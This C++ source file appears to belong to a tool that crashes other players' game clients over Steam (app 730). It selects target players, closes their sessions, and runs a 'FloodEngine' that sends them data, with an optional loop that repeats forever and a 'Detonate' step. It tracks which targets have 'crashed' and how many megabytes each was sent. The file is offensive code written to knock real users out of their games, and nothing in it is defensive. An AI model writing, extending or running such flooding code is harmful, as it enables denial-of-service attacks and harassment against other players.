#include "CrashThread.h"
#include "AppState.h"

#include <cstdio>

#include "../Steam/FloodEngine.h"
#include "../Steam/Target.h"

namespace app {

void CrashThread(std::vector<Player> targetPlayers, bool forever)
{
	{
		std::lock_guard<std::mutex> lk(g_state.mtx);
		g_state.status = "Initializing Steam...";
	}

	if (!g_state.steam.Init("730")) {
		std::lock_guard<std::mutex> lk(g_state.mtx);
		g_state.status = "Steam init failed (Steam running?)";
		g_state.crashing = false;
		return;
	}

	std::uint64_t localId = g_state.steam.LocalSteamId();
	std::vector<Target> targets;
	for (const Player& p : targetPlayers) {
		if (p.steamId == localId)
			continue;
		Target target;
		target.steamId = p.steamId;
		target.name    = p.name;
		target.Prepare();

		g_state.steam.CloseSessionWith(&target.identityType);

		targets.push_back(target);
	}

	if (targets.empty()) {
		std::lock_guard<std::mutex> lk(g_state.mtx);
		g_state.status = "No valid targets";
		g_state.crashing = false;
		return;
	}

	{
		std::lock_guard<std::mutex> lk(g_state.mtx);
		g_state.targetStatuses.clear();
		for (const Target& t : targets) {
			TargetStatus s;
			s.name   = t.name;
			s.state  = "queued";
			s.mbSent = 0.0;
			g_state.targetStatuses.push_back(s);
		}
	}

	FloodOptions options;

	FloodEngine engine(g_state.steam);
	{
		std::lock_guard<std::mutex> lk(g_state.mtx);
		g_state.activeEngine = &engine;
	}

	auto statusCb = [&](const char* phase, const std::vector<Target>& ts) {
		std::vector<TargetStatus> statuses;
		statuses.reserve(ts.size());
		std::size_t activeCount = 0;
		double totalMb = 0.0;
		for (const Target& t : ts) {
			TargetStatus s;
			s.name   = t.name;
			s.mbSent = (double)t.bytesSent / 1e6;
			totalMb += s.mbSent;
			if (t.disconnected)
				s.state = "crashed";
			else if (t.failed)
				s.state = "failed";
			else {
				s.state = phase;
				++activeCount;
			}
			statuses.push_back(std::move(s));
		}

		char buf[128];
		snprintf(buf, sizeof(buf), "%s: %zu active, %.1fMB", phase, activeCount, totalMb);

		std::lock_guard<std::mutex> lk(g_state.mtx);
		g_state.targetStatuses = std::move(statuses);
		g_state.status         = buf;
	};

	auto isConnected = [&](std::uint64_t steamId) -> bool {
		std::lock_guard<std::mutex> lk(g_state.mtx);
		if (!g_state.gameOpen)
			return true;
		for (const Player& p : g_state.players)
			if (p.steamId == steamId)
				return true;
		return false;
	};

	engine.Run(targets, options, statusCb, isConnected, true, !forever);
	engine.Detonate(targets, options, statusCb);

	std::size_t crashedCount = 0;
	for (const Target& t : targets)
		if (t.disconnected)
			++crashedCount;

	{
		std::lock_guard<std::mutex> lk(g_state.mtx);
		for (std::size_t i = 0; i < targets.size() && i < g_state.targetStatuses.size(); ++i) {
			g_state.targetStatuses[i].state  = targets[i].disconnected ? "crashed"
											  : targets[i].failed       ? "failed" : "done (still connected)";
			g_state.targetStatuses[i].mbSent = (double)targets[i].bytesSent / 1e6;
		}

		char buf[96];
		snprintf(buf, sizeof(buf), "Done - %zu/%zu crashed", crashedCount, targets.size());
		g_state.status       = buf;
		g_state.activeEngine = nullptr;
		g_state.crashing     = false;
	}
}

}
